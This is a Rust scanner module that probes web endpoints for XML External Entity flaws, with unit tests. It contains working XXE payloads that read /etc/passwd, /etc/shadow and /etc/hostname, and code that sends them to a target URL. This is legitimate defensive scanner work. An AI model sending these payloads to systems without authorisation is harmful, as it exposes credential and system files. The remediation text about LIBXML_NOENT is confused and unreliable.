use async_trait::async_trait;
use reqwest::Client;

use crate::core::scanner::checks::VulnerabilityCheck;
use crate::core::scanner::crawler::ScanTarget;
use crate::core::scanner::findings::{Confidence, Evidence, Finding, Severity, VulnerabilityType};
use crate::shared::error::BurpResult;

pub struct XxeCheck;

/// XXE payloads — each is an XML body to POST
const XXE_PAYLOADS: &[(&str, &str, &str)] = &[
    // (name, payload, success_indicator)
    (
        "Basic XXE — file:///etc/passwd",
        r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data><name>&xxe;</name></data>"#,
        "root:x:0:0",
    ),
    (
        "Basic XXE — file:///etc/shadow",
        r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><data><name>&xxe;</name></data>"#,
        "root:",
    ),
    (
        "Parameter entity XXE",
        r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY % xxe SYSTEM "file:///etc/passwd"><!ENTITY callhome "%xxe;">]><data><name>&callhome;</name></data>"#,
        "root:x:0:0",
    ),
    (
        "XXE via SYSTEM with error",
        r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///nonexistent敏感file">]><data><name>&xxe;</name></data>"#,
        "No such file",
    ),
    (
        "Blind XXE with parameter entity",
        r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname"><!ENTITY callhome "%xxe;">]><data><name>&callhome;</name></data>"#,
        "",
    ),
];

/// Check if XXE was successful based on response content
fn detect_xxe(response_body: &str, success_indicator: &str) -> Option<XxeResult> {
    let body_lower = response_body.to_lowercase();

    // Direct file content match
    if !success_indicator.is_empty() && body_lower.contains(&success_indicator.to_lowercase()) {
        return Some(XxeResult {
            severity: Severity::Critical,
            confidence: Confidence::Certain,
            description: format!(
                "XXE vulnerability confirmed. Server returned content matching '{}' which indicates \
                 external entity expansion succeeded. Attackers can read arbitrary files on the server.",
                success_indicator
            ),
        });
    }

    // XML parsing error indicators (server processed our XML)
    let xml_indicators = [
        "xml",
        "entity",
        "dtd",
        "doctype",
        "system",
        "parser",
        "malformed",
        "not well-formed",
        "invalid",
    ];

    let has_xml_error = xml_indicators
        .iter()
        .any(|indicator| body_lower.contains(indicator));

    // Check for parsed content (server processed XML and returned result)
    let has_parsed_content = body_lower.contains("<name>")
        || body_lower.contains("parsed")
        || body_lower.contains("imported");

    // If we see XML-related content in the response, the server parsed our XML
    if has_xml_error || has_parsed_content {
        // Check if the response changed compared to a normal request
        return Some(XxeResult {
            severity: Severity::High,
            confidence: Confidence::Firm,
            description: "XXE vulnerability likely. Server parsed XML input with external entities. \
                The server may be vulnerable to XML External Entity attacks."
                .to_string(),
        });
    }

    None
}

struct XxeResult {
    severity: Severity,
    confidence: Confidence,
    description: String,
}

#[async_trait]
impl VulnerabilityCheck for XxeCheck {
    fn name(&self) -> &str {
        "xxe"
    }

    fn description(&self) -> &str {
        "Detects XML External Entity (XXE) vulnerabilities via POST XML injection"
    }

    fn vulnerability_types(&self) -> Vec<VulnerabilityType> {
        vec![VulnerabilityType::SensitiveDataExposure]
    }

    fn needs_params(&self) -> bool {
        true
    }

    async fn check_with_params(
        &self,
        url: &str,
        _params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let target = crate::core::scanner::crawler::ScanTarget {
            url: url.to_string(),
            method: "GET".into(),
            body: None,
            content_type: None,
            source: "scanner".into(),
            params: Vec::new(),
        };
        self.check_with_target(&target, _params, client).await
    }

    async fn check_with_target(
        &self,
        target: &ScanTarget,
        _params: &[String],
        client: &Client,
    ) -> BurpResult<Vec<Finding>> {
        let mut findings = Vec::new();
        let url = &target.url;

        // Get baseline response with normal XML
        let baseline_xml = r#"<?xml version="1.0" encoding="UTF-8"?><data><name>test</name></data>"#;
        let baseline_resp = client
            .post(url)
            .header("Content-Type", "application/xml")
            .body(baseline_xml)
            .send()
            .await;
        let baseline_body = match baseline_resp {
            Ok(resp) => resp.text().await.unwrap_or_default(),
            Err(_) => return Ok(findings),
        };
        let baseline_len = baseline_body.len();

        // Test each XXE payload
        for (name, payload, success_indicator) in XXE_PAYLOADS {
            let response = client
                .post(url)
                .header("Content-Type", "application/xml")
                .body(*payload)
                .send()
                .await;

            if let Ok(resp) = response {
                let body = resp.text().await.unwrap_or_default();

                if let Some(result) = detect_xxe(&body, success_indicator) {
                    findings.push(
                        Finding::new(
                            VulnerabilityType::SensitiveDataExposure,
                            result.severity,
                            result.confidence,
                            "XML External Entity (XXE)".to_string(),
                            url.to_string(),
                            Evidence {
                                request: format!("POST {} with XXE payload: {}", url, name),
                                response: result.description.clone(),
                                response_snippet: Some(body.clone()),
                                payload: Some(payload.to_string()),
                                highlighting: None,
                            },
                        )
                        .with_description(&result.description)
                        .with_remediation(
                            "Disable external entity loading in XML parsers. \
                             Use LIBXML_NOENT and LIBXML_DTDLOAD flags carefully. \
                             Validate and sanitize XML input. Use JSON instead of XML when possible. \
                             Implement Content-Type validation."
                        )
                        .with_cwe("CWE-611"),
                    );

                    // Only report the most severe finding
                    break;
                } else if body.len() != baseline_len && !body.is_empty() {
                    // Response length changed significantly — possible XXE
                    let len_diff = (body.len() as f64 - baseline_len as f64).abs();
                    if len_diff > baseline_len as f64 * 0.5 || len_diff > 100.0 {
                        findings.push(
                            Finding::new(
                                VulnerabilityType::SensitiveDataExposure,
                                Severity::Medium,
                                Confidence::Tentative,
                                "Possible XML External Entity (XXE)".to_string(),
                                url.to_string(),
                                Evidence {
                                    request: format!("POST {} with XXE payload: {}", url, name),
                                    response: "Response length changed significantly after XXE payload".to_string(),
                                    response_snippet: Some(body),
                                    payload: Some(payload.to_string()),
                                    highlighting: None,
                                },
                            )
                            .with_description(
                                "The server response changed after sending an XXE payload. \
                                 This may indicate the server processes XML with external entities enabled."
                            )
                            .with_remediation(
                                "Disable external entity loading in XML parsers. \
                                 Use LIBXML_NOENT and LIBXML_DTDLOAD flags carefully."
                            )
                            .with_cwe("CWE-611"),
                        );
                        break;
                    }
                }
            }
        }

        Ok(findings)
    }

    async fn check(&self, _url: &str, _client: &Client) -> BurpResult<Vec<Finding>> {
        Ok(Vec::new())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn xxe_check_name() {
        assert_eq!(XxeCheck.name(), "xxe");
    }

    #[test]
    fn xxe_check_description() {
        assert!(!XxeCheck.description().is_empty());
    }

    #[test]
    fn xxe_check_types() {
        let types = XxeCheck.vulnerability_types();
        assert_eq!(types.len(), 1);
    }

    #[test]
    fn xxe_check_needs_params() {
        assert!(XxeCheck.needs_params());
    }

    #[test]
    fn xxe_payloads_not_empty() {
        assert!(!XXE_PAYLOADS.is_empty());
    }

    #[test]
    fn detect_xxe_with_passwd_content() {
        let body = "<html><div>root:x:0:0:root:/root:/bin/bash</div></html>";
        let result = detect_xxe(body, "root:x:0:0");
        assert!(result.is_some());
        let r = result.unwrap();
        assert_eq!(r.severity, Severity::Critical);
        assert_eq!(r.confidence, Confidence::Certain);
    }

    #[test]
    fn detect_xxe_with_xml_error() {
        let body = "<html><div>XML parser error: entity not found</div></html>";
        let result = detect_xxe(body, "");
        assert!(result.is_some());
        let r = result.unwrap();
        assert_eq!(r.severity, Severity::High);
    }

    #[test]
    fn no_false_positive_on_normal_html() {
        let body = "<html><head><title>Normal page</title></head><body><h1>Hello</h1></body></html>";
        let result = detect_xxe(body, "root:x:0:0");
        assert!(result.is_none());
    }
}
